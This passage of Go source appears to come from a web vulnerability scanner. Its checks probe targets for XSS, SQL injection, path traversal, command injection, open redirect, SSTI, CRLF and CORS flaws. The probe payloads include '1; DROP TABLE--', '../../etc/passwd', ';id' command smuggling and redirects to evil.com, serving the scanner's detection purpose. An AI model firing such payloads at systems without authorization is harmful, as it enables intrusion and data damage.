						Description: fmt.Sprintf("Reflected XSS via %s: %s reflected without encoding in response", ir.ContentType, xp.desc),
					}))
				}
			}
		}
	}

	return findings
}

// targetBase returns target without its query string, fragment or trailing
// slash, for checks that probe paths below it (/.git/HEAD, /oauth/authorize).
func targetBase(target string) string {
	u, err := url.Parse(target)
	if err != nil || u.Host == "" {
		return strings.TrimRight(target, "/")
	}
	return u.Scheme + "://" + u.Host + strings.TrimRight(u.EscapedPath(), "/")
}

// paramsOr returns the names of the query parameters already in target, in a
// stable order, so checks test the parameters the application really uses.
// When the URL has none, it returns fallback: the names a check guesses at.
func paramsOr(target string, fallback ...string) []string {
	u, err := url.Parse(target)
	if err != nil {
		return fallback
	}
	q := u.Query()
	if len(q) == 0 {
		return fallback
	}
	names := make([]string, 0, len(q))
	for k := range q {
		names = append(names, k)
	}
	sort.Strings(names)
	return names
}

// forParams runs check once for each parameter paramsOr picks and collects
// the findings.
func forParams(target string, fallback []string, check func(param string) []Finding) []Finding {
	var out []Finding
	for _, p := range paramsOr(target, fallback...) {
		out = append(out, check(p)...)
	}
	return out
}

// extractOrDiscoverParams extracts parameters from the URL query string. If
// none are found, it falls back to discoverParams which fetches the page and
// mines HTML form inputs and response body patterns.
func extractOrDiscoverParams(s *Scanner, target string, client *http.Client) []string {
	if u, err := url.Parse(target); err == nil {
		if parsed, err2 := url.ParseQuery(u.RawQuery); err2 == nil && len(parsed) > 0 {
			params := make([]string, 0, len(parsed))
			for k := range parsed {
				params = append(params, k)
			}
			sort.Strings(params)
			return params
		}
	}
	// Fallback: discover parameters from page content.
	discovered := s.discoverParams(target, client)
	if len(discovered) > 0 {
		return discovered
	}
	return []string{"q", "id", "search", "name"} // last-resort common param names
}

func (s *Scanner) checkDOMXSS(target string, client *http.Client) []Finding {
	body, resp, err := doGet(client, target)
	if err != nil {
		return nil
	}
	// Only report when BOTH a user-controlled source AND a dangerous sink
	// are present — this dramatically reduces false positives.
	// These are detection signatures for the scanner, not executable code.
	sources := []string{
		"location.hash", "location.search", "location.href",
		"document.URL", "document.referrer", "window.name", "postMessage",
	}
	sinks := []string{"innerHTML", ".src=", "location.href="}

	var foundSource, foundSink string
	for _, src := range sources {
		if strings.Contains(body, src) {
			foundSource = src
			break
		}
	}
	if foundSource == "" {
		return nil
	}
	for _, sink := range sinks {
		if strings.Contains(body, sink) {
			foundSink = sink
			break
		}
	}
	if foundSink == "" {
		return nil
	}

	return []Finding{withRaw(resp, body, Finding{
		CheckName:   "xss-dom-sinks",
		Severity:    SeverityLow,
		Confidence:  ConfidenceLow,
		URL:         target,
		Evidence:    fmt.Sprintf("DOM source '%s' and sink '%s' both present in response", foundSource, foundSink),
		Description: "Potential DOM XSS: response contains both a user-controlled source and a dangerous JavaScript sink",
	})}
}

func (s *Scanner) checkTagInjection(target string, client *http.Client) []Finding {
	return forParams(target, []string{"q"}, func(param string) []Finding {
		return s.checkTagInjectionParam(target, client, param)
	})
}

func (s *Scanner) checkTagInjectionParam(target string, client *http.Client, param string) []Finding {
	payload := "\"><img src=x onerror=alert(1)>"
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && rendersHTML(resp) && strings.Contains(body, "<img src=x onerror=alert(1)>") {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "xss-tag-injection",
			Severity:    SeverityHigh,
			URL:         testURL,
			Parameter:   param,
			Payload:     payload,
			Evidence:    truncate(body, 200),
			Description: "HTML tag injection: event handler attribute reflected without sanitization",
		})}
	}
	postBody := injectBodyParam(nil, param, payload)
	body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
	if err == nil && rendersHTML(resp) && strings.Contains(body, "<img src=x onerror=alert(1)>") {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "xss-tag-injection",
			Severity:    SeverityHigh,
			URL:         target,
			Parameter:   param + " (POST body)",
			Payload:     payload,
			Evidence:    truncate(body, 200),
			Description: "HTML tag injection: event handler attribute reflected in POST response without sanitization",
		})}
	}
	return nil
}

// --- SQL Injection Checks ---

func (s *Scanner) checkErrorSQLi(target string, client *http.Client) []Finding {
	payloads := []string{"'", "\"", "' OR '1'='1", "1; DROP TABLE--"}
	sqlErrors := []string{
		"you have an error in your sql syntax",
		"unclosed quotation mark",
		"pg_query", "pg_exec",
		"sqlite3_", "near \"",
		"mysql_", "mysqli_",
		"ORA-", "SP2-",
		"SQLSTATE[",
		"syntax error at or near",
	}

	// Use discovered parameters; fall back to "id".
	params := extractOrDiscoverParams(s, target, client)
	if len(params) == 0 {
		params = []string{"id"}
	}

	for _, param := range params {
		for _, payload := range payloads {
			for _, ir := range injectPayload(target, param, payload) {
				body, resp, err := doInjectedRequest(client, ir)
				if err == nil {
					lower := strings.ToLower(body)
					for _, errStr := range sqlErrors {
						if strings.Contains(lower, strings.ToLower(errStr)) {
							return []Finding{withRaw(resp, body, Finding{
								CheckName:   "sqli-error",
								Severity:    SeverityCritical,
								URL:         ir.Request.URL.String(),
								Parameter:   ir.Param,
								Payload:     payload,
								Evidence:    "SQL error: " + errStr,
								Description: fmt.Sprintf("Error-based SQL injection via %s: database error message exposed in response", ir.ContentType),
							})}
						}
					}
				}
			}
		}
	}
	return nil
}

func (s *Scanner) checkBooleanSQLi(target string, client *http.Client) []Finding {
	return forParams(target, []string{"id"}, func(param string) []Finding {
		return s.checkBooleanSQLiParam(target, client, param)
	})
}

func (s *Scanner) checkBooleanSQLiParam(target string, client *http.Client, param string) []Finding {
	// GET-based boolean blind SQLi with baseline comparison
	baselineURL := injectParam(target, param, "1")
	baselineBody, _, errB := doGet(client, baselineURL)
	if errB == nil && len(baselineBody) > 0 {
		trueURL := injectParam(target, param, "1 OR 1=1")
		falseURL := injectParam(target, param, "1 AND 1=2")
		trueBody, _, err1 := doGet(client, trueURL)
		falseBody, _, err2 := doGet(client, falseURL)
		if err1 == nil && err2 == nil {
			if f := booleanSQLiCheck(baselineBody, trueBody, falseBody, "sqli-boolean", trueURL, param); f != nil {
				return []Finding{*f}
			}
		}
	}

	// POST-based boolean blind SQLi with baseline comparison
	baselinePost := injectBodyParam(nil, param, "1")
	baselineBody, _, errB = doPost(client, target, "application/x-www-form-urlencoded", baselinePost)
	if errB == nil && len(baselineBody) > 0 {
		truePost := injectBodyParam(nil, param, "1 OR 1=1")
		falsePost := injectBodyParam(nil, param, "1 AND 1=2")
		trueBody, _, err1 := doPost(client, target, "application/x-www-form-urlencoded", truePost)
		falseBody, _, err2 := doPost(client, target, "application/x-www-form-urlencoded", falsePost)
		if err1 == nil && err2 == nil {
			if f := booleanSQLiCheck(baselineBody, trueBody, falseBody, "sqli-boolean", target, param+" (POST body)"); f != nil {
				return []Finding{*f}
			}
		}
	}
	return nil
}

// booleanSQLiCheck compares baseline, true-condition, and false-condition responses.
// Returns a finding only when BOTH conditions are met:
//  1. True response is similar to baseline (same hash OR length within 5%)
//  2. False response differs from baseline (different hash AND length differs by >5%)
func booleanSQLiCheck(baseline, trueBody, falseBody string, checkName, targetURL, param string) *Finding {
	baseLen := len(baseline)
	if baseLen == 0 {
		return nil
	}

	baseHash := sha256.Sum256([]byte(baseline))
	trueHash := sha256.Sum256([]byte(trueBody))
	falseHash := sha256.Sum256([]byte(falseBody))

	// True response should be similar to baseline: same hash or length within 5%
	trueSameHash := baseHash == trueHash
	trueLenDiff := len(trueBody) - baseLen
	if trueLenDiff < 0 {
		trueLenDiff = -trueLenDiff
	}
	trueLenPct := float64(trueLenDiff) / float64(baseLen)
	trueSimilar := trueSameHash || trueLenPct <= 0.05

	// False response should differ from baseline: different hash AND length differs by >5%
	falseSameHash := baseHash == falseHash
	falseLenDiff := len(falseBody) - baseLen
	if falseLenDiff < 0 {
		falseLenDiff = -falseLenDiff
	}
	falseLenPct := float64(falseLenDiff) / float64(baseLen)
	falseDiffers := !falseSameHash && falseLenPct > 0.05

	if !trueSimilar || !falseDiffers {
		return nil
	}

	evidence := fmt.Sprintf("baseline=%d (hash=%x), true=%d (hash=%x, len_pct=%.1f%%), false=%d (hash=%x, len_pct=%.1f%%)",
		baseLen, baseHash[:8], len(trueBody), trueHash[:8], trueLenPct*100, len(falseBody), falseHash[:8], falseLenPct*100)
	return &Finding{
		CheckName:   checkName,
		Severity:    SeverityHigh,
		URL:         targetURL,
		Parameter:   param,
		Payload:     "1 OR 1=1 vs 1 AND 1=2",
		Evidence:    evidence,
		Description: "Boolean-based blind SQL injection: true condition matches baseline (hash/length), false condition diverges — confirmed via dual content comparison",
	}
}

func (s *Scanner) checkTimeSQLi(target string, client *http.Client) []Finding {
	return forParams(target, []string{"id"}, func(param string) []Finding {
		return s.checkTimeSQLiParam(target, client, param)
	})
}

func (s *Scanner) checkTimeSQLiParam(target string, client *http.Client, param string) []Finding {
	type timeSQLiPayload struct {
		sleep   string
		confirm string
	}
	payloads := []timeSQLiPayload{
		{"1' AND SLEEP(3)--", "1' AND SLEEP(0)--"},
		{"1; WAITFOR DELAY '0:0:3'--", "1; WAITFOR DELAY '0:0:0'--"},
		{"1' AND pg_sleep(3)--", "1' AND pg_sleep(0)--"},
	}
	baselineURL := injectParam(target, param, "1")
	var baselineGET time.Duration
	for i := 0; i < 2; i++ {
		bStart := time.Now()
		_, _, bErr := doGet(client, baselineURL)
		if bErr != nil {
			break
		}
		baselineGET += time.Since(bStart)
	}
	baselineGET /= 2
	for _, p := range payloads {
		testURL := injectParam(target, param, p.sleep)
		start := time.Now()
		_, _, err := doGet(client, testURL)
		elapsed := time.Since(start)
		if err == nil && elapsed > baselineGET+2500*time.Millisecond {
			confirmURL := injectParam(target, param, p.confirm)
			cStart := time.Now()
			_, _, cErr := doGet(client, confirmURL)
			cElapsed := time.Since(cStart)
			if cErr == nil && cElapsed < baselineGET+2500*time.Millisecond {
				return []Finding{{
					CheckName:   "sqli-time",
					Severity:    SeverityCritical,
					URL:         testURL,
					Parameter:   param,
					Payload:     p.sleep,
					Evidence:    fmt.Sprintf("baseline=%v, sleep=%v, confirm(0)=%v", baselineGET.Round(time.Millisecond), elapsed.Round(time.Millisecond), cElapsed.Round(time.Millisecond)),
					Description: "Time-based blind SQL injection: confirmed by baseline comparison and zero-delay confirmation",
				}}
			}
		}
		var baselinePOST time.Duration
		for i := 0; i < 2; i++ {
			bPost := injectBodyParam(nil, param, "1")
			bStart := time.Now()
			_, _, bErr := doPost(client, target, "application/x-www-form-urlencoded", bPost)
			if bErr != nil {
				break
			}
			baselinePOST += time.Since(bStart)
		}
		baselinePOST /= 2
		postBody := injectBodyParam(nil, param, p.sleep)
		start = time.Now()
		_, _, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
		elapsed = time.Since(start)
		if err == nil && elapsed > baselinePOST+2500*time.Millisecond {
			confirmPost := injectBodyParam(nil, param, p.confirm)
			cStart := time.Now()
			_, _, cErr := doPost(client, target, "application/x-www-form-urlencoded", confirmPost)
			cElapsed := time.Since(cStart)
			if cErr == nil && cElapsed < baselinePOST+2500*time.Millisecond {
				return []Finding{{
					CheckName:   "sqli-time",
					Severity:    SeverityCritical,
					URL:         target,
					Parameter:   param + " (POST body)",
					Payload:     p.sleep,
					Evidence:    fmt.Sprintf("baseline=%v, sleep=%v, confirm(0)=%v", baselinePOST.Round(time.Millisecond), elapsed.Round(time.Millisecond), cElapsed.Round(time.Millisecond)),
					Description: "Time-based blind SQL injection via POST: confirmed by baseline comparison and zero-delay confirmation",
				}}
			}
		}
	}
	return nil
}

func (s *Scanner) checkUnionSQLi(target string, client *http.Client) []Finding {
	return forParams(target, []string{"id"}, func(param string) []Finding {
		return s.checkUnionSQLiParam(target, client, param)
	})
}

func (s *Scanner) checkUnionSQLiParam(target string, client *http.Client, param string) []Finding {
	// Phase 1: Use ORDER BY to find column count (try 1..20 until error).
	columnCount := 0
	for n := 1; n <= 20; n++ {
		orderPayload := fmt.Sprintf("1 ORDER BY %d--", n)
		testURL := injectParam(target, param, orderPayload)
		body, resp, err := doGet(client, testURL)
		if err != nil || resp == nil {
			break
		}
		lower := strings.ToLower(body)
		// Detect a genuine "column out of range" SQL error. Crucially we do NOT
		// match the literal payload text "order by" (a reflecting app echoes it
		// back, self-triggering on n=1 and reporting 0 columns) nor the bare word
		// "error" (present on many benign pages) — both caused false negatives.
		isError := strings.Contains(lower, "unknown column") || // MySQL: Unknown column 'N' in 'order clause'
			strings.Contains(lower, "order by position") || // Postgres: ORDER BY position N is not in select list
			strings.Contains(lower, "is out of range") ||
			strings.Contains(lower, "you have an error in your sql syntax") ||
			strings.Contains(lower, "sqlstate[") ||
			strings.Contains(lower, "ora-") ||
			strings.Contains(lower, "syntax error at or near")
		if isError {
			columnCount = n - 1
			break
		}
	}

	// Phase 2: If ORDER BY found column count, build precise UNION SELECT NULL,...,NULL.
	if columnCount > 0 {
		nulls := make([]string, columnCount)
		for i := range nulls {
			nulls[i] = "NULL"
		}
		payload := fmt.Sprintf("' UNION SELECT %s--", strings.Join(nulls, ","))

		// GET probe
		testURL := injectParam(target, param, payload)
		body, resp, err := doGet(client, testURL)
		if err == nil && resp != nil && resp.StatusCode == 200 && len(body) > 50 {
			errorPayload := fmt.Sprintf("' UNION SELECT %s FROM nonexistent_table_pry--", strings.Join(nulls, ","))
			errorURL := injectParam(target, param, errorPayload)
			errorBody, _, _ := doGet(client, errorURL)
			if body != errorBody {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "sqli-union",
					Severity:    SeverityHigh,
					Confidence:  ConfidenceHigh,
					URL:         testURL,
					Parameter:   param,
					Payload:     payload,
					Evidence:    fmt.Sprintf("ORDER BY determined %d columns; UNION SELECT returned valid 200 response (%d bytes) differing from error response (%d bytes)", columnCount, len(body), len(errorBody)),
					Description: "UNION-based SQL injection confirmed via ORDER BY column enumeration and valid UNION SELECT response",
				})}
			}
		}

		// POST probe
		postBody := injectBodyParam(nil, param, payload)
		body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
		if err == nil && resp != nil && resp.StatusCode == 200 && len(body) > 50 {
			errorPayload := fmt.Sprintf("' UNION SELECT %s FROM nonexistent_table_pry--", strings.Join(nulls, ","))
			errorPost := injectBodyParam(nil, param, errorPayload)
			errorBody, _, _ := doPost(client, target, "application/x-www-form-urlencoded", errorPost)
			if body != errorBody {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "sqli-union",
					Severity:    SeverityHigh,
					Confidence:  ConfidenceHigh,
					URL:         target,
					Parameter:   param + " (POST body)",
					Payload:     payload,
					Evidence:    fmt.Sprintf("ORDER BY determined %d columns; UNION SELECT via POST returned valid 200 (%d bytes) differing from error (%d bytes)", columnCount, len(body), len(errorBody)),
					Description: "UNION-based SQL injection via POST confirmed via ORDER BY column enumeration",
				})}
			}
		}
	}

	// Phase 3: Fallback — ORDER BY didn't work, try static payloads with higher threshold.
	fallbackPayloads := []string{
		"' UNION SELECT NULL--",
		"' UNION SELECT NULL,NULL--",
		"' UNION SELECT NULL,NULL,NULL--",
	}

	// Compare each payload with a harmless value of the same length, so a page
	// that just echoes the input does not look different.
	for _, payload := range fallbackPayloads {
		control := strings.Repeat("a", len(payload))
		normalBody, _, _ := doGet(client, injectParam(target, param, control))
		testURL := injectParam(target, param, payload)
		body, resp, err := doGet(client, testURL)
		if err == nil && resp != nil && !strings.Contains(strings.ToLower(body), "error") && len(body) > 50 {
			diff := len(body) - len(normalBody)
			if diff < 0 {
				diff = -diff
			}
			// Require >20% length difference to reduce false positives.
			if len(normalBody) > 0 && diff*100/len(normalBody) > 20 {
				return []Finding{{
					CheckName:   "sqli-union",
					Severity:    SeverityMedium,
					Confidence:  ConfidenceLow,
					URL:         testURL,
					Parameter:   param,
					Payload:     payload,
					Evidence:    fmt.Sprintf("Response differs from normal (union: %d bytes vs normal: %d bytes, %d%% difference)", len(body), len(normalBody), diff*100/len(normalBody)),
					Description: "Potential UNION-based SQL injection: response content changes with UNION SELECT payload (ORDER BY enumeration failed, lower confidence)",
				}}
			}
		}

		postBodyStr := injectBodyParam(nil, param, payload)
		body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBodyStr)
		if err == nil && resp != nil && !strings.Contains(strings.ToLower(body), "error") && len(body) > 50 {
			normalPost := injectBodyParam(nil, param, strings.Repeat("a", len(payload)))
			normalPostBody, _, _ := doPost(client, target, "application/x-www-form-urlencoded", normalPost)
			diff := len(body) - len(normalPostBody)
			if diff < 0 {
				diff = -diff
			}
			if len(normalPostBody) > 0 && diff*100/len(normalPostBody) > 20 {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "sqli-union",
					Severity:    SeverityMedium,
					Confidence:  ConfidenceLow,
					URL:         target,
					Parameter:   param + " (POST body)",
					Payload:     payload,
					Evidence:    fmt.Sprintf("Response differs from normal (union: %d bytes vs normal: %d bytes, %d%% difference)", len(body), len(normalPostBody), diff*100/len(normalPostBody)),
					Description: "Potential UNION-based SQL injection via POST (ORDER BY enumeration failed, lower confidence)",
				})}
			}
		}
	}
	return nil
}

// --- Path Traversal Checks ---

func (s *Scanner) checkLinuxTraversal(target string, client *http.Client) []Finding {
	return forParams(target, []string{"file"}, func(param string) []Finding {
		return s.checkLinuxTraversalParam(target, client, param)
	})
}

func (s *Scanner) checkLinuxTraversalParam(target string, client *http.Client, param string) []Finding {
	payload := "../../../../../../../etc/passwd"
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && strings.Contains(body, "root:") && strings.Contains(body, "/bin/") {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "traversal-linux",
			Severity:    SeverityHigh,
			URL:         testURL,
			Parameter:   param,
			Payload:     payload,
			Evidence:    "File contains root: entry",
			Description: "Path traversal: /etc/passwd content exposed through directory traversal",
		})}
	}
	postBody := injectBodyParam(nil, param, payload)
	body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
	if err == nil && strings.Contains(body, "root:") && strings.Contains(body, "/bin/") {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "traversal-linux",
			Severity:    SeverityHigh,
			URL:         target,
			Parameter:   param + " (POST body)",
			Payload:     payload,
			Evidence:    "File contains root: entry",
			Description: "Path traversal via POST: /etc/passwd content exposed through directory traversal",
		})}
	}
	return nil
}

func (s *Scanner) checkWindowsTraversal(target string, client *http.Client) []Finding {
	return forParams(target, []string{"file"}, func(param string) []Finding {
		return s.checkWindowsTraversalParam(target, client, param)
	})
}

func (s *Scanner) checkWindowsTraversalParam(target string, client *http.Client, param string) []Finding {
	payload := "..\\..\\..\\..\\windows\\win.ini"
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && (strings.Contains(body, "[extensions]") || strings.Contains(body, "[fonts]")) {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "traversal-windows",
			Severity:    SeverityHigh,
			URL:         testURL,
			Parameter:   param,
			Payload:     payload,
			Evidence:    "File contains [extensions] or [fonts] section",
			Description: "Path traversal: Windows win.ini exposed through directory traversal",
		})}
	}
	postBody := injectBodyParam(nil, param, payload)
	body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
	if err == nil && (strings.Contains(body, "[extensions]") || strings.Contains(body, "[fonts]")) {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "traversal-windows",
			Severity:    SeverityHigh,
			URL:         target,
			Parameter:   param + " (POST body)",
			Payload:     payload,
			Evidence:    "File contains [extensions] or [fonts] section",
			Description: "Path traversal via POST: Windows win.ini exposed through directory traversal",
		})}
	}
	return nil
}

func (s *Scanner) checkNullByteTraversal(target string, client *http.Client) []Finding {
	return forParams(target, []string{"file"}, func(param string) []Finding {
		return s.checkNullByteTraversalParam(target, client, param)
	})
}

func (s *Scanner) checkNullByteTraversalParam(target string, client *http.Client, param string) []Finding {
	payload := "../../../etc/passwd%00"
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && strings.Contains(body, "root:") {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "traversal-null",
			Severity:    SeverityHigh,
			URL:         testURL,
			Parameter:   param,
			Payload:     payload,
			Evidence:    "Null byte bypass successful",
			Description: "Path traversal with null byte bypass: file extension truncated by null byte",
		})}
	}
	postBody := injectBodyParam(nil, param, payload)
	body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
	if err == nil && strings.Contains(body, "root:") {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "traversal-null",
			Severity:    SeverityHigh,
			URL:         target,
			Parameter:   param + " (POST body)",
			Payload:     payload,
			Evidence:    "Null byte bypass successful via POST",
			Description: "Path traversal via POST with null byte bypass: file extension truncated by null byte",
		})}
	}
	return nil
}

// --- Command Injection Checks ---

func (s *Scanner) checkPipeCmdI(target string, client *http.Client) []Finding {
	return s.checkCmdInjection(target, client, "|id", "cmdi-pipe", "Pipe command injection")
}

func (s *Scanner) checkSemicolonCmdI(target string, client *http.Client) []Finding {
	return s.checkCmdInjection(target, client, ";id", "cmdi-semicolon", "Semicolon command injection")
}

func (s *Scanner) checkBacktickCmdI(target string, client *http.Client) []Finding {
	return s.checkCmdInjection(target, client, "`id`", "cmdi-backtick", "Backtick command injection")
}

func (s *Scanner) checkCmdInjection(target string, client *http.Client, payload, checkName, desc string) []Finding {
	return forParams(target, []string{"cmd"}, func(param string) []Finding {
		return s.checkCmdInjectionParam(target, client, payload, checkName, desc, param)
	})
}

func (s *Scanner) checkCmdInjectionParam(target string, client *http.Client, payload, checkName, desc string, param string) []Finding {
	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && strings.Contains(body, "uid=") && strings.Contains(body, "gid=") {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   checkName,
			Severity:    SeverityCritical,
			URL:         testURL,
			Parameter:   param,
			Payload:     payload,
			Evidence:    "Command output (uid/gid) found in response",
			Description: desc + ": system command output reflected in response",
		})}
	}
	postBody := injectBodyParam(nil, param, payload)
	body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
	if err == nil && strings.Contains(body, "uid=") && strings.Contains(body, "gid=") {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   checkName,
			Severity:    SeverityCritical,
			URL:         target,
			Parameter:   param + " (POST body)",
			Payload:     payload,
			Evidence:    "Command output (uid/gid) found in POST response",
			Description: desc + " via POST: system command output reflected in response",
		})}
	}
	return nil
}

// --- Open Redirect Checks ---

func (s *Scanner) checkParamRedirect(target string, client *http.Client) []Finding {
	redirectParams := paramsOr(target, "url", "redirect", "next", "return", "redir", "goto", "target", "destination")
	evilURL := "https://evil.com"

	for _, param := range redirectParams {
		testURL := injectParam(target, param, evilURL)
		_, resp, err := s.doGetNoFollow(testURL)
		if err != nil || resp == nil {
			continue
		}
		location := resp.Header.Get("Location")
		if strings.HasPrefix(location, "https://evil.com") || strings.HasPrefix(location, "//evil.com") {
			return []Finding{{
				CheckName:   "redirect-param",
				Severity:    SeverityLow,
				URL:         testURL,
				Parameter:   param,
				Payload:     evilURL,
				Evidence:    "Location: " + location,
				Description: "Open redirect: application redirects to attacker-controlled URL",
			}}
		}
	}
	return nil
}

func (s *Scanner) checkHeaderRedirect(target string, client *http.Client) []Finding {
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("X-Forwarded-Host", "evil.com")
	noFollowClient := &http.Client{
		Timeout: client.Timeout,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	resp, err := noFollowClient.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	location := resp.Header.Get("Location")
	if strings.Contains(location, "evil.com") {
		return []Finding{{
			CheckName:   "redirect-header",
			Severity:    SeverityMedium,
			URL:         target,
			Payload:     "X-Forwarded-Host: evil.com",
			Evidence:    "Location: " + location,
			Description: "Host header injection leading to open redirect",
		}}
	}
	return nil
}

// --- SSTI Checks ---

func (s *Scanner) checkJinjaSSTI(target string, client *http.Client) []Finding {
	return forParams(target, []string{"name"}, func(param string) []Finding {
		return s.checkJinjaSSTIParam(target, client, param)
	})
}

func (s *Scanner) checkJinjaSSTIParam(target string, client *http.Client, param string) []Finding {
	// Use a large unique product to eliminate false positives from common page content
	payload := "{{1337*1337}}"
	expected := "1787569"
	// Confirmation probe: second expression unlikely to appear naturally
	confirmPayload := "{{13*37}}"
	confirmExpected := "481"

	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && strings.Contains(body, expected) {
		// Confirm with second probe
		confirmURL := injectParam(target, param, confirmPayload)
		confirmBody, _, cerr := doGet(client, confirmURL)
		if cerr == nil && strings.Contains(confirmBody, confirmExpected) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "ssti-jinja",
				Severity:    SeverityCritical,
				Confidence:  ConfidenceHigh,
				URL:         testURL,
				Parameter:   param,
				Payload:     payload,
				Evidence:    fmt.Sprintf("Expression {{1337*1337}} evaluated to %s; confirmation {{13*37}} evaluated to %s", expected, confirmExpected),
				Description: "Server-side template injection (Jinja2/Twig): two independent template expressions evaluated, confirming SSTI",
			})}
		}
	}
	postBody := injectBodyParam(nil, param, payload)
	body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
	if err == nil && strings.Contains(body, expected) {
		confirmPost := injectBodyParam(nil, param, confirmPayload)
		confirmBody, _, cerr := doPost(client, target, "application/x-www-form-urlencoded", confirmPost)
		if cerr == nil && strings.Contains(confirmBody, confirmExpected) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "ssti-jinja",
				Severity:    SeverityCritical,
				Confidence:  ConfidenceHigh,
				URL:         target,
				Parameter:   param + " (POST body)",
				Payload:     payload,
				Evidence:    fmt.Sprintf("Expression {{1337*1337}} evaluated to %s; confirmation {{13*37}} evaluated to %s", expected, confirmExpected),
				Description: "Server-side template injection via POST (Jinja2/Twig): two independent expressions confirmed SSTI",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkFreemarkerSSTI(target string, client *http.Client) []Finding {
	return forParams(target, []string{"name"}, func(param string) []Finding {
		return s.checkFreemarkerSSTIParam(target, client, param)
	})
}

func (s *Scanner) checkFreemarkerSSTIParam(target string, client *http.Client, param string) []Finding {
	payload := "${1337*1337}"
	expected := "1787569"
	// Confirmation probe with different expression
	confirmPayload := "${13*37}"
	confirmExpected := "481"

	testURL := injectParam(target, param, payload)
	body, resp, err := doGet(client, testURL)
	if err == nil && strings.Contains(body, expected) {
		confirmURL := injectParam(target, param, confirmPayload)
		confirmBody, _, cerr := doGet(client, confirmURL)
		if cerr == nil && strings.Contains(confirmBody, confirmExpected) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "ssti-freemarker",
				Severity:    SeverityCritical,
				Confidence:  ConfidenceHigh,
				URL:         testURL,
				Parameter:   param,
				Payload:     payload,
				Evidence:    fmt.Sprintf("Expression ${1337*1337} evaluated to %s; confirmation ${13*37} evaluated to %s", expected, confirmExpected),
				Description: "Server-side template injection (Freemarker/EL): two independent template expressions evaluated, confirming SSTI",
			})}
		}
	}
	postBody := injectBodyParam(nil, param, payload)
	body, resp, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
	if err == nil && strings.Contains(body, expected) {
		confirmPost := injectBodyParam(nil, param, confirmPayload)
		confirmBody, _, cerr := doPost(client, target, "application/x-www-form-urlencoded", confirmPost)
		if cerr == nil && strings.Contains(confirmBody, confirmExpected) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "ssti-freemarker",
				Severity:    SeverityCritical,
				Confidence:  ConfidenceHigh,
				URL:         target,
				Parameter:   param + " (POST body)",
				Payload:     payload,
				Evidence:    fmt.Sprintf("Expression ${1337*1337} evaluated to %s; confirmation ${13*37} evaluated to %s", expected, confirmExpected),
				Description: "Server-side template injection via POST (Freemarker/EL): two independent expressions confirmed SSTI",
			})}
		}
	}
	return nil
}

// --- CRLF Injection ---

func (s *Scanner) checkCRLF(target string, client *http.Client) []Finding {
	return forParams(target, []string{"q"}, func(param string) []Finding {
		return s.checkCRLFParam(target, client, param)
	})
}

func (s *Scanner) checkCRLFParam(target string, client *http.Client, param string) []Finding {
	payload := "%0d%0aInjected-Header:%20true"
	testURL := injectParam(target, param, payload)
	_, resp, err := s.doGetNoFollow(testURL)
	if err != nil || resp == nil {
		return nil
	}
	if resp.Header.Get("Injected-Header") == "true" {
		return []Finding{{
			CheckName:   "crlf-injection",
			Severity:    SeverityMedium,
			URL:         testURL,
			Parameter:   param,
			Payload:     payload,
			Evidence:    "Injected-Header: true present in response",
			Description: "CRLF injection: attacker can inject arbitrary HTTP headers",
		}}
	}
	return nil
}

// --- CORS Misconfiguration ---

func (s *Scanner) checkCORS(target string, client *http.Client) []Finding {
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("Origin", "https://evil.com")
	resp, err := client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))

	acao := resp.Header.Get("Access-Control-Allow-Origin")
	if acao == "https://evil.com" || acao == "*" {
		acac := resp.Header.Get("Access-Control-Allow-Credentials")
		var severity Severity
		var description string
		if acao == "*" && strings.ToLower(acac) == "true" {
			// Browsers reject wildcard + credentials per the Fetch spec (§3.2.5).
			// Non-browser tools can still exploit this, but browser-based attacks fail.
			severity = SeverityMedium
			description = "CORS misconfiguration: wildcard origin + credentials=true is browser-inert (browsers reject this combination per the Fetch spec), but non-browser tools and server-side SSRF can still exploit it. Downgrade to reflected-origin policy or remove the credentials flag."
		} else if strings.ToLower(acac) == "true" {
